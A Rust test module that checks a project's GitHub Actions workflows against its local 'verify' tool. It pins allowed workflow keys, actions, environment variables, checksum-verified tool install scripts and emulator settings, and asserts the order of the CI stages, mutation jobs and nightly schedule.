    const ANDROID_YML: &str = include_str!("../../.github/workflows/android.yml");
    const ANDROID_EMULATOR_YML: &str = include_str!("../../.github/workflows/android-emulator.yml");
    /// The text of the night, which `verify` does not replay ([`NOT_REPLAYED`]).
    const NIGHTLY_YML: &str = include_str!("../../.github/workflows/nightly.yml");

    /// The workflow of the emulator tests, which `verify` does not replay: the drift tests check
    /// it all the same, with what an emulator needs on top ([`EMULATOR_JOB_KEYS`]…).
    const EMULATOR: &str = "android-emulator.yml";

    /// The workflows that `verify` replays, by file name: each one runs only its own stages.
    const REPLAYED: [(&str, Workflow); 9] = [
        ("android.yml", Workflow::Android),
        ("design.yml", Workflow::Design),
        ("ffi.yml", Workflow::Ffi),
        ("gate-mutation.yml", Workflow::GateMutation),
        ("ios.yml", Workflow::Ios),
        ("repo.yml", Workflow::Repo),
        ("rust.yml", Workflow::Rust),
        ("style.yml", Workflow::Style),
        ("web.yml", Workflow::Web),
    ];

    /// The workflows that `verify` does not replay, and why.
    const NOT_REPLAYED: [(&str, &str); 3] = [
        (
            "android-emulator.yml",
            "an emulator needs KVM, which the Coder workspace lacks: GitHub only, on two API levels",
        ),
        ("ci-gate.yml", "it waits for the checks of a PR on GitHub"),
        (
            "nightly.yml",
            "a signal of the night, never a check of a merge: each fuzz target for 45 s, and \
             the mutation of the whole of design/",
        ),
    ];

    /// The keys a replayed workflow, its jobs and its steps may have. What is left out could
    /// change a command or its verdict without the stages seeing it: `defaults` (a shell or a
    /// directory), `if` on a job (a job skipped on PRs), `continue-on-error`, `container`,
    /// `services`, `strategy`, `working-directory`, `shell`.
    const WORKFLOW_KEYS: [&str; 6] = ["name", "on", "permissions", "concurrency", "env", "jobs"];
    const JOB_KEYS: [&str; 5] = ["name", "runs-on", "timeout-minutes", "env", "steps"];
    const STEP_KEYS: [&str; 6] = ["name", "uses", "with", "run", "env", "if"];
    const PULL_REQUEST_KEYS: [&str; 2] = ["types", "paths"];

    /// What the emulator workflow may have on top: the matrix of its API levels
    /// ([`EMULATOR_STRATEGY`]), the id of the step whose cache holds the AVD, and the timeout of
    /// the step that runs the tests ([`EMULATOR_TESTS_TIMEOUT`]). `continue-on-error` stays out,
    /// as everywhere.
    const EMULATOR_JOB_KEYS: [&str; 6] = [
        "name",
        "runs-on",
        "timeout-minutes",
        "env",
        "steps",
        "strategy",
    ];
    const EMULATOR_STEP_KEYS: [&str; 8] = [
        "name",
        "uses",
        "with",
        "run",
        "env",
        "if",
        "id",
        "timeout-minutes",
    ];

    /// The strategy of the emulator job, leaf by leaf: a job by API level (`ci_pins` compares
    /// them with the catalog), each one run to its end whatever the other gives, and the snapshot
    /// options of its tests. API 26 boots cold: started from its snapshot, its system server went
    /// down after the boot was reported, and the runner failed on its first adb command, then
    /// hung on the kill of the emulator until the job timed out (2026-12-18). API 37.0 starts
    /// from its snapshot. Neither saves its state on exit.
    const EMULATOR_STRATEGY: [(&str, &str); 7] = [
        ("strategy.fail-fast", "false"),
        ("strategy.matrix.api-level[0]", "26"),
        ("strategy.matrix.api-level[1]", "37.0"),
        ("strategy.matrix.include[0].api-level", "26"),
        (
            "strategy.matrix.include[0].snapshot",
            "-no-snapshot-load -no-snapshot-save",
        ),
        ("strategy.matrix.include[1].api-level", "37.0"),
        ("strategy.matrix.include[1].snapshot", "-no-snapshot-save"),
    ];

    /// The minutes the step that runs the instrumented tests may take, the only step with a
    /// timeout: a hung emulator fails the job then, not at the timeout of the job.
    const EMULATOR_TESTS_TIMEOUT: &str = "15";

    /// The action of the emulator workflow on top of [`ACTIONS`], and its inputs: the runner that
    /// starts the emulator and runs its script.
    const EMULATOR_ACTIONS: [(&str, &[&str]); 1] = [(
        "ReactiveCircus/android-emulator-runner",
        &[
            "api-level",
            "target",
            "arch",
            "force-avd-creation",
            "emulator-options",
            "disable-animations",
            "script",
        ],
    )];

    /// The condition of the step that creates the AVD, in the emulator workflow only: it runs when
    /// the cache does not hold the AVD yet, before the tests, and changes none of their verdicts.
    const AVD_IF: &str = "steps.avd.outputs.cache-hit != 'true'";

    /// The scripts the emulator runner may run, with their exact text: the second runs the
    /// instrumented tests, each line a command whose failure fails the step, but the last. It
    /// comes after both runs of the tests and ends the crash reporter of the emulator, which can
    /// hold the emulator past its kill until the job times out; it goes on if the reporter is
    /// already gone, and can hide no verdict of the tests.
    const EMULATOR_SCRIPTS: [&str; 2] = [
        "echo \"The AVD and its snapshot are ready.\"",
        EMULATOR_TESTS,
    ];
    const EMULATOR_TESTS: &str = "adb shell cmd uimode night no
sh android/gradlew -p android --offline :app:connectedDebugAndroidTest -Pandroid.testInstrumentationRunnerArguments.scheme=light
adb shell cmd uimode night yes
sh android/gradlew -p android --offline :app:connectedDebugAndroidTest -Pandroid.testInstrumentationRunnerArguments.scheme=dark
killall -INT crashpad_handler || true
";

    /// What a single-line run of the emulator workflow may not hold, as no stage replays it: an
    /// operator that could hide its failure, or run something else.
    const SHELL_OPERATORS: [&str; 7] = ["|", "&", ";", "$(", "`", ">", "<"];

    /// The actions a replayed workflow may use, pinned by commit, and the inputs each may take.
    /// Each one sets up a tool or a cache, or keeps a file of the run: none can change a command.
    /// setup-gradle checks the checksum of each Gradle wrapper jar before any build, and caches
    /// the Gradle home with its open source provider, or leaves it to actions/cache
    /// ([`GRADLE_CACHE`]); its init scripts change no task.
    const ACTIONS: [(&str, &[&str]); 7] = [
        ("actions/cache", &["path", "key"]),
        ("actions/checkout", &["persist-credentials", "fetch-depth"]),
        (
            "actions/setup-node",
            &["node-version", "cache", "cache-dependency-path"],
        ),
        ("taiki-e/install-action", &["tool", "fallback"]),
        ("Swatinem/rust-cache", &["save-if"]),
        (
            "gradle/actions/setup-gradle",
            &["cache-provider", "validate-wrappers"],
        ),
        (
            "actions/upload-artifact",
            &["name", "path", "if-no-files-found", "retention-days"],
        ),
    ];

    /// What the uploads keep, and nothing else of the runner: the report of the end-to-end tests
    /// of web/, the screenshots of the iOS app, the result bundles of its failed tests, and its
    /// unsigned .ipa; the reports of the builds and the failed screenshots of android/, and those
    /// of its instrumented tests.
    const UPLOADS: [&str; 6] = [
        "web/playwright-report/",
        "ios/SchussTests/__Snapshots__/\nios/build/snapshot-failures/\nios/build/ui-screenshots/\n",
        "ios/build/results/",
        "ios/build/Schuss.ipa",
        "android/*/build/reports/\nandroid/app/build/paparazzi/failures/\n",
        "android/app/build/reports/androidTests/",
    ];

    /// The environment the workflows may set, and why none of it changes a verdict: tool pins
    /// (checked by `ci_pins`; those of macOS only reach the scripts of [`MACOS_ONLY`]), the commit
    /// range, the colour of cargo's output, CI builds from scratch (`CARGO_INCREMENTAL`), and the
    /// time zone of the tests of `SchussKit`, which `verify` sets too (`ci_pins`).
    const ALLOWED_ENV: [&str; 32] = [
        "CARGO_TERM_COLOR",
        "CARGO_INCREMENTAL",
        "CARGO_NEXTEST",
        "CARGO_SUPPLY_CHAIN",
        "CARGO_MUTANTS",
        "CARGO_WASM_BINDGEN",
        "CARGO_NDK",
        "JDK_VERSION",
        "JDK_SHA256",
        "ANDROID_CMDLINE_TOOLS",
        "ANDROID_CMDLINE_TOOLS_SHA256",
        "ANDROID_PACKAGES",
        "ANDROID_NDK_HOME",
        "ANDROID_NDK_ROOT",
        "OSV_SCANNER_VERSION",
        "OSV_SCANNER_SHA256",
        "ACTIONLINT_VERSION",
        "ACTIONLINT_SHA256",
        "SHELLCHECK_VERSION",
        "SHELLCHECK_SHA256",
        "SWIFT_VERSION",
        "SWIFT_SHA256",
        "XCODE_VERSION",
        "SIMULATOR",
        "SIMULATOR_OS",
        "XCODEGEN_VERSION",
        "XCODEGEN_SHA256",
        "MUTER_VERSION",
        "MUTER_SHA256",
        "BASE_SHA",
        "HEAD_SHA",
        "TZ",
    ];

    /// What actions/cache may keep, with its key: the AVD of an API level, with its keys and its
    /// system image, and what Gradle downloads, by the files that name it (`ci_pins`).
    const AVD_CACHE: [&str; 2] = [
        "~/.android/avd/*\n~/.android/adb*\n\
         /usr/local/lib/android/sdk/system-images/android-${{ matrix.api-level }}\n",
        "avd-${{ matrix.api-level }}-default-x86_64",
    ];
    const GRADLE_CACHE: [&str; 2] = [
        "~/.gradle/caches/modules-2\n~/.gradle/wrapper/dists\n",
        "gradle-dependencies-${{ hashFiles('android/gradle/**', 'android/**/*.lockfile') }}",
    ];

    /// The only condition a step may have: the commit check and the mutation of the diff need the
    /// range of a PR, and `verify` always has one.
    const ALLOWED_IF: &str = "github.event_name == 'pull_request'";

    /// The conditions an upload may have besides: none (a file of a green run, the .ipa),
    /// `always()` and `failure()`. An upload runs no command: it cannot change a verdict.
    const UPLOAD_IF: [&str; 2] = ["always()", "failure()"];
    const UPLOAD: &str = "actions/upload-artifact@";

    /// The JDK and the SDK packages of the android lane, as android.yml and the emulator workflow
    /// install them.
    const JDK_BLOCK: &str = r#"curl -sSfL -o "$RUNNER_TEMP/jdk.tgz" \
  "https://github.com/adoptium/temurin21-binaries/releases/download/jdk-${JDK_VERSION/+/%2B}/OpenJDK21U-jdk_x64_linux_hotspot_${JDK_VERSION/+/_}.tar.gz"
echo "${JDK_SHA256}  $RUNNER_TEMP/jdk.tgz" | sha256sum -c -
mkdir -p "$RUNNER_TEMP/jdk"
tar -xzf "$RUNNER_TEMP/jdk.tgz" -C "$RUNNER_TEMP/jdk" --strip-components=1
echo "JAVA_HOME=$RUNNER_TEMP/jdk" >> "$GITHUB_ENV"
echo "$RUNNER_TEMP/jdk/bin" >> "$GITHUB_PATH"
"#;
    const SDK_BLOCK: &str = r#"curl -sSfL -o "$RUNNER_TEMP/cmdline-tools.zip" \
  "https://dl.google.com/android/repository/commandlinetools-linux-${ANDROID_CMDLINE_TOOLS}_latest.zip"
echo "${ANDROID_CMDLINE_TOOLS_SHA256}  $RUNNER_TEMP/cmdline-tools.zip" | sha256sum -c -
unzip -q "$RUNNER_TEMP/cmdline-tools.zip" -d "$RUNNER_TEMP"
rm -rf "$ANDROID_HOME/cmdline-tools/latest"
mv "$RUNNER_TEMP/cmdline-tools" "$ANDROID_HOME/cmdline-tools/latest"
read -ra packages <<< "$ANDROID_PACKAGES"
"$ANDROID_HOME/cmdline-tools/latest/bin/sdkmanager" --install "${packages[@]}"
"#;

    /// The download of what Gradle needs, before any step that builds or tests: the only step
    /// that is tried again, three times at most (`ci_pins` runs it), since a repository can
    /// refuse a download. Its last attempt gives the verdict of the step.
    const GRADLE_DOWNLOAD: &str = "Download the dependencies of Gradle";
    const GRADLE_BLOCK: &str = r#"for wait in 30 60 120; do
  if sh android/gradlew -p android resolveDependencies; then
    exit 0
  fi
  echo "::warning::resolveDependencies failed: next attempt in $wait s"
  sleep "$wait"
done
sh android/gradlew -p android resolveDependencies
"#;

    /// The multi-line runs, by workflow and step name, with their exact text: each one installs
    /// a tool, whose versions and checksums `ci_pins` compares with the Dockerfile, downloads
    /// what Gradle needs, or lets the emulator use KVM.
    const INSTALL_BLOCKS: [(&str, &str, &str); 11] = [
        ("android.yml", GRADLE_DOWNLOAD, GRADLE_BLOCK),
        (EMULATOR, GRADLE_DOWNLOAD, GRADLE_BLOCK),
        (
            "repo.yml",
            "Install actionlint and shellcheck",
            r#"curl -sSfL -o "$RUNNER_TEMP/actionlint.tgz" \
  "https://github.com/rhysd/actionlint/releases/download/v${ACTIONLINT_VERSION}/actionlint_${ACTIONLINT_VERSION}_linux_amd64.tar.gz"
echo "${ACTIONLINT_SHA256}  $RUNNER_TEMP/actionlint.tgz" | sha256sum -c -
curl -sSfL -o "$RUNNER_TEMP/shellcheck.txz" \
  "https://github.com/koalaman/shellcheck/releases/download/v${SHELLCHECK_VERSION}/shellcheck-v${SHELLCHECK_VERSION}.linux.x86_64.tar.xz"
echo "${SHELLCHECK_SHA256}  $RUNNER_TEMP/shellcheck.txz" | sha256sum -c -
mkdir -p "$RUNNER_TEMP/bin"
tar -xzf "$RUNNER_TEMP/actionlint.tgz" -C "$RUNNER_TEMP/bin" actionlint
tar -xJf "$RUNNER_TEMP/shellcheck.txz" -C "$RUNNER_TEMP/bin" --strip-components=1 \
  "shellcheck-v${SHELLCHECK_VERSION}/shellcheck"
echo "$RUNNER_TEMP/bin" >> "$GITHUB_PATH"
"#,
        ),
        (
            "ios.yml",
            "Install Swift",
            r#"curl -sSfL -o "$RUNNER_TEMP/swift.tar.gz" \
  "https://download.swift.org/swift-${SWIFT_VERSION}-release/ubuntu2404/swift-${SWIFT_VERSION}-RELEASE/swift-${SWIFT_VERSION}-RELEASE-ubuntu24.04.tar.gz"
echo "${SWIFT_SHA256}  $RUNNER_TEMP/swift.tar.gz" | sha256sum -c -
mkdir -p "$RUNNER_TEMP/swift"
tar -xzf "$RUNNER_TEMP/swift.tar.gz" -C "$RUNNER_TEMP/swift" --strip-components=1
"$RUNNER_TEMP/swift/usr/bin/swift" --version
echo "$RUNNER_TEMP/swift/usr/bin" >> "$GITHUB_PATH"
"#,
        ),
        (
            "ios.yml",
            "Install shellcheck",
            r#"curl -sSfL -o "$RUNNER_TEMP/shellcheck.txz" \
  "https://github.com/koalaman/shellcheck/releases/download/v${SHELLCHECK_VERSION}/shellcheck-v${SHELLCHECK_VERSION}.linux.x86_64.tar.xz"
echo "${SHELLCHECK_SHA256}  $RUNNER_TEMP/shellcheck.txz" | sha256sum -c -
mkdir -p "$RUNNER_TEMP/bin"
tar -xJf "$RUNNER_TEMP/shellcheck.txz" -C "$RUNNER_TEMP/bin" --strip-components=1 \
  "shellcheck-v${SHELLCHECK_VERSION}/shellcheck"
echo "$RUNNER_TEMP/bin" >> "$GITHUB_PATH"
"#,
        ),
        ("android.yml", "Install the JDK", JDK_BLOCK),
        (
            "android.yml",
            "Install the packages of the Android SDK",
            SDK_BLOCK,
        ),
        (
            "android.yml",
            "Install OSV-Scanner",
            r#"mkdir -p "$RUNNER_TEMP/bin"
curl -sSfL -o "$RUNNER_TEMP/bin/osv-scanner" \
  "https://github.com/google/osv-scanner/releases/download/v${OSV_SCANNER_VERSION}/osv-scanner_linux_amd64"
echo "${OSV_SCANNER_SHA256}  $RUNNER_TEMP/bin/osv-scanner" | sha256sum -c -
chmod +x "$RUNNER_TEMP/bin/osv-scanner"
echo "$RUNNER_TEMP/bin" >> "$GITHUB_PATH"
"#,
        ),
        (EMULATOR, "Install the JDK", JDK_BLOCK),
        (
            EMULATOR,
            "Install the packages of the Android SDK",
            SDK_BLOCK,
        ),
        (
            EMULATOR,
            "Let the runner use KVM",
            r#"echo 'KERNEL=="kvm", GROUP="kvm", MODE="0666", OPTIONS+="static_node=kvm"' \
  | sudo tee /etc/udev/rules.d/99-kvm4all.rules
sudo udevadm control --reload-rules
sudo udevadm trigger --name-match=kvm
"#,
        ),
    ];

    fn workflow_text(workflow: Workflow) -> &'static str {
        match workflow {
            Workflow::Rust => RUST_YML,
            Workflow::Repo => REPO_YML,
            Workflow::GateMutation => GATE_MUTATION_YML,
            Workflow::Ffi => FFI_YML,
            Workflow::Design => DESIGN_YML,
            Workflow::Style => STYLE_YML,
            Workflow::Web => WEB_YML,
            Workflow::Ios => IOS_YML,
            Workflow::Android => ANDROID_YML,
        }
    }

    fn every_stage() -> impl Iterator<Item = &'static super::Stage> {
        STAGES.iter().chain(MUTATION_STAGES)
    }

    fn steps(text: &str) -> Vec<Step> {
        workflow::read(text)
            .unwrap()
            .jobs
            .into_iter()
            .flat_map(|job| job.steps)
            .collect()
    }

    /// The words of each single-line run, as the shell splits them: an argument with a space
    /// in it can never match one.
    fn commands(text: &str) -> Vec<Vec<String>> {
        steps(text)
            .into_iter()
            .filter_map(|step| step.run)
            .filter(|run| !run.contains('\n'))
            .map(|run| run.split_whitespace().map(str::to_owned).collect())
            .collect()
    }

    fn words(argv: &[&str]) -> Vec<String> {
        argv.iter().map(|word| (*word).to_owned()).collect()
    }

    fn drive_to_string(results: Vec<(&'static str, Verdict)>) -> (String, u8) {
        let mut out = Vec::new();
        let code = drive("verify", results, &mut out);
        (String::from_utf8(out).unwrap(), code)
    }

    #[test]
    fn mutants_adds_the_mutation_of_the_diff_after_the_battery() {
        let battery = stage_names(Options::default());
        let with_mutants = stage_names(Options {
            mutants: true,
            ..Options::default()
        });
        assert_eq!(with_mutants[..battery.len()], battery[..]);
        assert_eq!(
            with_mutants[battery.len()..],
            [
                "mutants",
                "gate-mutation",
                "design-mutation",
                "style-mutation",
                "web-mutation",
                "android-mutation"
            ]
        );
    }

    #[test]
    fn mutants_command_locks_every_cargo_call_and_keeps_it_offline_when_asked() {
        assert_eq!(
            mutants_command(false).join(" "),
            "cargo mutants --in-diff target/mutants.diff --test-tool nextest --all-features \
             --copy-vcs=true --cargo-arg=--locked"
        );
        assert_eq!(
            mutants_command(true).join(" "),
            "cargo mutants --in-diff target/mutants.diff --test-tool nextest --all-features \
             --copy-vcs=true --cargo-arg=--locked --cargo-arg=--offline"
        );
    }

    #[test]
    fn mutants_found_reads_the_count_that_cargo_mutants_announces() {
        assert_eq!(mutants_found("Found 2 mutants to test"), Some(2));
        assert_eq!(mutants_found("Found 1 mutant to test\n"), Some(1));
        assert_eq!(mutants_found("Found 0 mutants to test"), Some(0));
        for line in [
            "2 mutants tested in 6s: 2 caught",
            "Found 2 mutants",
            "Found 2 mutants to",
            "Found 2 tests to test",
            "Found 2 mutants to test now",
            "Found two mutants to test",
            "found 2 mutants to test",
            "",
        ] {
            assert_eq!(mutants_found(line), None, "{line:?}");
        }
    }

    #[test]
    fn mutants_tested_reads_the_count_of_the_summary_of_cargo_mutants() {
        assert_eq!(
            mutants_tested("2 mutants tested in 6s: 2 caught"),
            Some("2 mutants tested".to_owned())
        );
        assert_eq!(
            mutants_tested("1 mutant tested in 3s: 1 caught\n"),
            Some("1 mutant tested".to_owned())
        );
        for line in [
            "Found 2 mutants to test",
            "2 mutants to test",
            "2 caught tested",
            "mutants tested",
            "2 mutants",
            "",
        ] {
            assert_eq!(mutants_tested(line), None, "{line:?}");
        }
    }

    #[test]
    fn mutate_diff_note_reads_what_the_mutation_of_a_diff_tested() {
        assert_eq!(
            mutate_diff_note("mutate-diff: 35 mutants tested"),
            Some("35 mutants tested".to_owned())
        );
        // Changed lines that hold no mutant: Stryker ran, and tested nothing.
        assert_eq!(
            mutate_diff_note("mutate-diff: 0 mutants tested"),
            Some("0 mutants tested".to_owned())
        );
        assert_eq!(
            mutate_diff_note("mutate-diff: nothing to mutate, no line changed since 0123abc"),
            Some("nothing to mutate".to_owned())
        );
        for line in [
            "35 mutants tested",
            "nothing to mutate",
            "mutate-diff: stryker failed: exit code 1",
            "mutate-diff: no report of Stryker: ENOENT",
            "> node scripts/mutate-diff.mjs",
            "",
        ] {
            assert_eq!(mutate_diff_note(line), None, "{line:?}");
        }
    }

    #[test]
    fn the_battery_runs_the_ci_stages_in_order() {
        assert_eq!(
            stage_names(Options::default()),
            [
                "fmt",
                "clippy",
                "doc",
                "no-std",
                "tests",
                "doctests",
                "deny",
                "audit",
                "fuzz-check",
                "bindings",
                "wasm-tests",
                "ios",
                "ios-sim",
                "npm",
                "commits",
                "repo-tests",
                "actionlint",
                "shellcheck",
                "npm-audit",
                "design-npm",
                "design-tests",
                "design-dist",
                "design-audit",
                "style-npm",
                "style-tests",
                "style-dist",
                "style-audit",
                "web-npm",
                "web-format",
                "web-lint",
                "web-types",
                "web-tests",
                "web-build",
                "web-e2e",
                "web-audit",
                "ios-format",
                "ios-kit",
                "ios-shellcheck",
                "android",
                "android-audit"
            ]
        );
    }

    #[test]
    fn every_stage_runs_a_command_line_of_its_workflow() {
        for stage in every_stage() {
            let lines = commands(workflow_text(stage.workflow));
            assert!(
                lines.contains(&words(&stage.argv(false))),
                "stage {} runs {:?}, which {:?} does not run: {lines:?}",
                stage.name,
                stage.argv(false),
                stage.workflow
            );
        }
        assert!(commands(REPO_YML).contains(&words(COMMITS)));
        assert!(
            commands(RUST_YML).contains(&words(MUTANTS_CI)),
            "rust.yml does not run the mutation of the diff"
        );
    }

    /// Every lockfile of npm in the repository, but those of installed packages, is audited by a
    /// stage of `verify` and by the same command line in its workflow: a lane that brings its own
    /// lockfile brings its own audit.
    #[test]
    fn every_lockfile_of_npm_is_audited_by_a_stage_and_its_workflow() {
        let listed = git_output(
            root(),
            &[
                "ls-files",
                "--cached",
                "--others",
                "--exclude-standard",
                "--",
                ":(glob)**/package-lock.json",
            ],
        )
        .unwrap();
        let lockfiles: Vec<&str> = listed
            .lines()
            .filter(|path| !path.split('/').any(|part| part == "node_modules"))
            .collect();
        for lane in [
            "package-lock.json",
            "design/package-lock.json",
            "style/package-lock.json",
            "web/package-lock.json",
        ] {
            assert!(lockfiles.contains(&lane), "{lane} is not in {lockfiles:?}");
        }
        for lockfile in lockfiles {
            let mut audit = vec!["node", "scripts/ci/npm-audit.mjs"];
            if let Some(dir) = lockfile.strip_suffix("/package-lock.json") {
                audit.push(dir);
            }
            let Some(stage) = every_stage().find(|stage| stage.argv(false) == audit) else {
                panic!("no stage of verify audits {lockfile} with {audit:?}");
            };
            assert!(
                commands(workflow_text(stage.workflow)).contains(&words(&audit)),
                "{:?} does not run {audit:?}",
                stage.workflow
            );
        }
    }

    /// On `main` the diff is empty: a job that mutates it installs, caches and runs nothing.
    #[test]
    fn the_mutation_jobs_run_on_a_pr_only() {
        let rust = MUTANTS_CI.join(" ");
        let android = crate::pitest::CI.join(" ");
        for (name, text, mutation) in [
            ("rust.yml", RUST_YML, rust.as_str()),
            ("android.yml", ANDROID_YML, android.as_str()),
            ("ios.yml", IOS_YML, MUTER),
        ] {
            let jobs = workflow::read(text).unwrap().jobs;
            let job = jobs
                .iter()
                .find(|job| {
                    job.steps
                        .iter()
                        .any(|step| step.run.as_deref() == Some(mutation))
                })
                .unwrap_or_else(|| panic!("{name} has no job that runs {mutation}"));
            for step in &job.steps {
                assert_eq!(
                    step.condition.as_deref(),
                    Some(ALLOWED_IF),
                    "{name}: job {} runs a step on main: {step:?}",
                    job.id
                );
            }
        }
    }

    /// `verify --mutants` runs Pitest in its own process: its stage stands for the line of
    /// android.yml, which runs the same code as a task, and with `--offline` where the task reads it.
    #[test]
    fn the_android_mutation_stage_is_the_task_of_android_yml() {
        let stage = MUTATION_STAGES
            .iter()
            .find(|stage| stage.name == crate::pitest::NAME)
            .unwrap();
        assert_eq!(stage.workflow, Workflow::Android);
        assert_eq!(stage.argv(false), crate::pitest::CI);
        let task: Vec<String> = stage.argv(true)[2..]
            .iter()
            .map(|arg| (*arg).to_owned())
            .collect();
        assert_eq!(
            crate::parse(&task),
            Ok(crate::Task::Pitest { offline: true })
        );
    }

    /// The command line of the mutation stage `name`, as its workflow writes it.
    fn mutation_line(name: &str) -> String {
        let stage = MUTATION_STAGES.iter().find(|stage| stage.name == name);
        stage.unwrap().argv(false).join(" ")
    }

    /// The mutation of the diff of design/ and of web/ starts from the merge base of the PR: the
    /// job that runs it checks out the whole history, without which git finds no merge base.
    #[test]
    fn a_job_that_mutates_the_diff_of_a_lane_checks_out_the_whole_history() {
        for (name, text, stage) in [
            ("design.yml", DESIGN_YML, "design-mutation"),
            ("web.yml", WEB_YML, "web-mutation"),
        ] {
            let mutation = mutation_line(stage);
            let jobs = workflow::read(text).unwrap().jobs;
            let depths: Vec<Option<&str>> = jobs
                .iter()
                .filter(|job| {
                    job.steps
                        .iter()
                        .any(|step| step.run.as_deref() == Some(mutation.as_str()))
                })
                .flat_map(|job| &job.steps)
                .filter(|step| {
                    step.uses
                        .as_deref()
                        .is_some_and(|uses| uses.starts_with("actions/checkout@"))
                })
                .map(|step| {
                    step.with
                        .iter()
                        .find(|(input, _)| input == "fetch-depth")
                        .map(|(_, depth)| depth.as_str())
                })
                .collect();
            assert_eq!(
                depths,
                [Some("0")],
                "{name}: the fetch-depth of the checkout of the job that runs {mutation}"
            );
        }
    }

    /// The design job mutates the changed lines only (#58): it may take 20 minutes at most, as
    /// the job of web/, and more than the 8 minutes that a Linux lane aims for (docs/agents.md).
    #[test]
    fn the_design_job_may_take_20_minutes_at_most() {
        let jobs = workflow::read(DESIGN_YML).unwrap().jobs;
        let timeouts: Vec<Option<&str>> = jobs.iter().map(|job| job.timeout.as_deref()).collect();
        let minutes: Vec<Option<u32>> = timeouts
            .iter()
            .map(|timeout| timeout.and_then(|text| text.parse().ok()))
            .collect();
        assert!(
            matches!(minutes.as_slice(), [Some(9..=20)]),
            "design.yml has one job, which may take 9 to 20 minutes: {timeouts:?}"
        );
    }

    /// The night mutates the whole of design/ (#58), in a job of its own: a red fuzz does not hide
    /// it. Each of its steps runs every night, and its Node is the one that `ci_pins` compares.
    #[test]
    fn the_night_mutates_the_whole_of_design_in_a_job_of_its_own() {
        const INSTALL: &str = "npm --prefix design ci --ignore-scripts";
        const MUTATION: &str = "npm --prefix design run test:mutation:full";
        let runs = |job: &workflow::Job| -> Vec<String> {
            job.steps
                .iter()
                .filter_map(|step| step.run.clone())
                .collect()
        };
        let jobs = workflow::read(NIGHTLY_YML).unwrap().jobs;
        let Some(job) = jobs.iter().find(|job| runs(job) == [INSTALL, MUTATION]) else {
            let all: Vec<Vec<String>> = jobs.iter().map(runs).collect();
            panic!(
                "no job of nightly.yml installs the tooling of design/, then runs {MUTATION}, \
                 and nothing else: {all:?}"
            );
        };
        for step in &job.steps {
            assert_eq!(
                step.condition, None,
                "nightly.yml: job {} does not run a step every night: {step:?}",
                job.id
            );
        }
        // Nothing else can skip the job or a step, nor turn a failure into a pass: no `if`, no
        // `continue-on-error`, no `needs`, no matrix.
        assert_eq!(
            job.keys,
            ["name", "runs-on", "timeout-minutes", "steps"],
            "nightly.yml: the keys of job {}",
            job.id
        );
        for step in &job.steps {
            only(
                "nightly.yml",
                "a step of the mutation",
                &step.keys,
                &["uses", "with", "run"],
            );
        }
        assert!(
            job.steps.iter().any(|step| step
                .uses
                .as_deref()
                .is_some_and(|uses| uses.starts_with("actions/setup-node@"))),
            "nightly.yml: job {} sets up no Node",
            job.id
        );
        // The whole of design/ took 51 min 30 on the runner, for 1474 mutants: under 75 minutes,
        // a slow runner or a module more would stop the night before its verdict.
        let minutes = job.timeout.as_deref().and_then(|text| text.parse().ok());
        assert!(
            minutes.is_some_and(|minutes: u32| minutes >= 75),
            "nightly.yml: job {} may take {:?} minutes, less than the 75 of a full mutation",
            job.id,
            job.timeout
        );
        // The install of the night is the one of design.yml, the stage `design-npm`.
        let install = STAGES.iter().find(|stage| stage.name == "design-npm");
        assert_eq!(install.unwrap().argv(false).join(" "), INSTALL);
    }

    /// The night is never a check of a merge: nothing of a PR or of a push starts it.
    #[test]
    fn the_night_runs_on_a_schedule_or_by_hand_only() {
        let events = workflow::read(NIGHTLY_YML).unwrap().events;
        assert_eq!(events, ["schedule", "workflow_dispatch"]);
    }

    /// The night runs once a night, every night: one cron, whose minute and hour are numbers,
    /// and whose day, month and weekday are `*`.
    #[test]
    fn the_night_runs_once_every_night() {
        let schedule = workflow::read(NIGHTLY_YML).unwrap().schedule;
        let [(path, cron)] = schedule.as_slice() else {
            panic!("nightly.yml: one cron, and nothing else in its schedule: {schedule:?}");
        };
        assert_eq!(path, "schedule[0].cron");
        let fields: Vec<&str> = cron.split(' ').collect();
        let [minute, hour, "*", "*", "*"] = fields.as_slice() else {
            panic!("nightly.yml: the cron {cron} does not run every day");
        };
        assert!(
            minute.parse().is_ok_and(|minute: u32| minute < 60)
                && hour.parse().is_ok_and(|hour: u32| hour < 24),
            "nightly.yml: the cron {cron} does not run once a day"
        );
    }

    /// The night can only read the repository: its token reads the contents and nothing else, in
    /// every job, no checkout leaves it in the clone, and each action is pinned by a commit.
    #[test]
    fn the_night_only_reads_the_repository_and_pins_its_actions() {
        let night = workflow::read(NIGHTLY_YML).unwrap();
        let permissions: Vec<(&str, &str)> = night
            .permissions
            .iter()
            .map(|(path, text)| (path.as_str(), text.as_str()))
            .collect();
        assert_eq!(permissions, [("permissions.contents", "read")]);
        for job in &night.jobs {
            assert!(
                !job.keys.iter().any(|key| key == "permissions"),
                "nightly.yml: job {} has permissions of its own",
                job.id
            );
            let uses = job
                .steps
                .iter()
                .filter_map(|step| Some((step, step.uses.as_ref()?)));
            let checkouts: Vec<&[(String, String)]> = uses
                .filter(|(_, uses)| pinned("nightly.yml", uses) == "actions/checkout")
                .map(|(step, _)| step.with.as_slice())
                .collect();
            assert_eq!(
                checkouts,
                [[("persist-credentials".to_owned(), "false".to_owned())]],
                "nightly.yml: job {} checks out once, and keeps no token",
                job.id
            );
        }
    }

    /// The single-line runs that check nothing: each installs targets of `no-std`, which
    /// `ci_pins` compares with the Dockerfile. `verify` does not replay them.
    fn installs_targets(line: &[String]) -> bool {
        match line {
            [rustup, target, add, targets @ ..] => {
                [rustup, target, add] == ["rustup", "target", "add"]
                    && !targets.is_empty()
                    && targets
                        .iter()
                        .all(|target| crate::no_std::TARGETS.contains(&target.as_str()))
            }
            _ => false,
        }
    }

    /// The single-line run that installs the browser of the end-to-end tests of web/, exactly
    /// [`PLAYWRIGHT_INSTALL`]: the Playwright of the lockfile, Chromium's headless shell. `verify`
    /// does not replay it, and `ci_pins` compares its version with the Dockerfile.
    fn installs_browser(line: &[String]) -> bool {
        line == words(PLAYWRIGHT_INSTALL)
    }

    #[test]
    fn a_browser_install_is_the_one_of_the_lockfile_only() {
        let line = |text: &str| text.split(' ').map(str::to_owned).collect::<Vec<_>>();
        assert!(installs_browser(&line(
            "npm --prefix web exec -- playwright install --with-deps --only-shell chromium"
        )));
        let install = words(PLAYWRIGHT_INSTALL);
        let job = workflow::Job::default();
        assert!(exempt(Workflow::Web, &job, &install));
        for workflow in [
            Workflow::Design,
            Workflow::Ffi,
            Workflow::GateMutation,
            Workflow::Ios,
            Workflow::Repo,
            Workflow::Rust,
            Workflow::Style,
            Workflow::Android,
        ] {
